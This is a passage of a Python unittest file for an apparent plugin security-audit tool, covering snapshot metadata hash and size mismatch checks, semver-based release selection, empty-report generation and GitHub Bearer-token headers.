
            summary, findings, status = self._snapshot_compare(
                {"plugin.json": source_bytes},
                corrupted,
                ref="v1.0.1-dev.gabc",
            )
            self.assertEqual(status.status, "failed")
            self.assertEqual(findings, [])
            self.assertTrue(
                "metadata snapshot size mismatch" in (status.detail or "")
                or "metadata snapshot hash mismatch" in (status.detail or ""),
                status.detail,
            )

    def test_snapshot_adapter_rejects_captured_root_metadata_size_hash_mismatch(self):
        with tempfile.TemporaryDirectory() as td:
            source_root = Path(td)
            source_bytes = b'{"name":"expected","version":"1.0.0"}'
            (source_root / "plugin.json").write_bytes(source_bytes)
            good_entry = audit_source_snapshot.SourceInventoryEntry(
                path="plugin.json",
                kind="file",
                size_bytes=len(source_bytes),
                git_blob_sha1=ap.git_blob_sha1(source_bytes),
                mode="100644",
            )
            snapshot = audit_source_snapshot.SourceSnapshot(
                repository="https://github.com/o/r",
                commit_sha="a" * 40,
                source_url="https://codeload.github.com/o/r/tar.gz/" + ("a" * 40),
                archive_sha256="0" * 64,
                archive_size_bytes=0,
                source_root=str(source_root),
                inventory=(good_entry,),
                plugin_json=b'{"name":"captured","version":"1.0.0"}',
                package_json=None,
            )

            summary, findings, status = self._snapshot_compare(
                {"plugin.json": b'{"name":"artifact","version":"2.0.0"}'},
                snapshot,
                ref="v1.0.0",
            )
            self.assertEqual(status.status, "failed")
            self.assertEqual(findings, [])
            self.assertTrue(
                "metadata snapshot size mismatch" in (status.detail or "")
                or "metadata snapshot hash mismatch" in (status.detail or ""),
                status.detail,
            )


# ---------------------------------------------------------------------------
# Shared release-selection (plugin_release_utils)
# ---------------------------------------------------------------------------


class TestPluginReleaseUtils(unittest.TestCase):
    """Tests for the shared release-selection logic."""

    def _rel(
        self,
        tag: str,
        prerelease: bool = False,
        zips: int = 1,
        published: str = "2024-01-01T00:00:00Z",
    ) -> dict:
        assets = [
            {"name": "plugin.zip", "browser_download_url": "https://x/plugin.zip"}
            for _ in range(zips)
        ]
        return {
            "tag_name": tag,
            "prerelease": prerelease,
            "assets": assets,
            "published_at": published,
        }

    def test_semver_order_v110_beats_v19(self):
        releases = [
            self._rel("v1.9.0"),
            self._rel("v1.10.0"),
        ]
        # Publication order: v1.9.0 first — semver ordering must win.
        result = pru.select_best_release(releases, allow_prerelease=False)
        self.assertEqual(result["tag_name"], "v1.10.0")

    def test_stable_beats_prerelease(self):
        releases = [
            self._rel("v2.0.0-beta.1", prerelease=True),
            self._rel("v1.0.0", prerelease=False),
        ]
        result = pru.select_best_release(releases, allow_prerelease=True)
        self.assertEqual(result["tag_name"], "v2.0.0-beta.1")

    def test_prerelease_eligible_for_testing_catalog(self):
        releases = [self._rel("v1.0.0-beta.1", prerelease=True)]
        result = pru.select_best_release(releases, allow_prerelease=True)
        self.assertIsNotNone(result)
        self.assertEqual(result["tag_name"], "v1.0.0-beta.1")

    def test_prerelease_excluded_from_stable_catalog(self):
        releases = [self._rel("v1.0.0-beta.1", prerelease=True)]
        result = pru.select_best_release(releases, allow_prerelease=False)
        self.assertIsNone(result)

    def test_zero_zips_excluded(self):
        releases = [self._rel("v2.0.0", zips=0), self._rel("v1.0.0", zips=1)]
        result = pru.select_best_release(releases, allow_prerelease=False)
        self.assertEqual(result["tag_name"], "v1.0.0")

    def test_multiple_zips_excluded(self):
        releases = [self._rel("v2.0.0", zips=2), self._rel("v1.0.0", zips=1)]
        result = pru.select_best_release(releases, allow_prerelease=False)
        self.assertEqual(result["tag_name"], "v1.0.0")

    def test_github_order_differs_from_semver(self):
        # GitHub returns newest by publication date; semver must win.
        releases = [
            self._rel("v1.0.1", published="2024-06-01T00:00:00Z"),
            self._rel("v2.0.0", published="2024-01-01T00:00:00Z"),
        ]
        result = pru.select_best_release(releases, allow_prerelease=False)
        self.assertEqual(result["tag_name"], "v2.0.0")

    def test_normalize_version_strips_v_prefix(self):
        self.assertEqual(pru.normalize_version("v1.2.3"), "1.2.3")

    def test_normalize_version_extracts_from_complex_tag(self):
        self.assertEqual(pru.normalize_version("release-0.7.1"), "0.7.1")

    def test_normalize_version_extracts_with_prerelease(self):
        result = pru.normalize_version("v1.0.0-beta.1")
        self.assertEqual(result, "1.0.0-beta.1")


# ---------------------------------------------------------------------------
# Empty-changed-repos report generation
# ---------------------------------------------------------------------------


class TestEmptyChangedRepos(unittest.TestCase):
    def test_changed_no_repos_writes_empty_reports(self):
        """--changed with no repos must produce empty JSON and Markdown reports."""
        with tempfile.TemporaryDirectory() as tmp:
            with (
                patch.object(ap, "load_policy", return_value=ap._default_policy()),
                patch.object(ap, "load_allowlist", return_value=[]),
                patch.object(ap, "get_changed_repos", return_value=[]),
            ):
                code = ap.main(
                    [
                        "--changed",
                        "--output-dir",
                        tmp,
                        "--plugins-file",
                        __file__,
                    ]
                )
            self.assertEqual(code, 0)
            json_path = os.path.join(tmp, "security-report.json")
            md_path = os.path.join(tmp, "security-report.md")
            self.assertTrue(os.path.exists(json_path))
            self.assertTrue(os.path.exists(md_path))
            data = json.loads(Path(json_path).read_text())
            self.assertEqual(data["report_count"], 0)
            self.assertEqual(data["reports"], [])
            md_content = Path(md_path).read_text()
            self.assertIn("No plugin repository changes were detected", md_content)


# ---------------------------------------------------------------------------
# GitHub Authorization header regression
# ---------------------------------------------------------------------------


class TestGitHubAuthHeader(unittest.TestCase):
    def test_auth_header_uses_bearer_token(self):
        """The Authorization header must use 'Bearer <token>', not a redacted placeholder."""
        import os as _os

        old = _os.environ.get("GITHUB_TOKEN")
        _os.environ["GITHUB_TOKEN"] = "my-real-token"
        try:
            session = ap._make_github_session()
            self.assertIn("Authorization", session.headers)
            auth = session.headers["Authorization"]
            self.assertTrue(
                auth.startswith("Bearer "), f"Expected 'Bearer <token>', got {auth!r}"
            )
            self.assertIn("my-real-token", auth)
        finally:
            if old is None:
                _os.environ.pop("GITHUB_TOKEN", None)
            else:
                _os.environ["GITHUB_TOKEN"] = old

    def test_no_auth_header_when_token_absent(self):
        """Without GITHUB_TOKEN, no Authorization header must be added."""
        import os as _os

        old = _os.environ.pop("GITHUB_TOKEN", None)
        try:
            session = ap._make_github_session()
            self.assertNotIn("Authorization", session.headers)
        finally:
            if old is not None:
                _os.environ["GITHUB_TOKEN"] = old


if __name__ == "__main__":
    unittest.main()
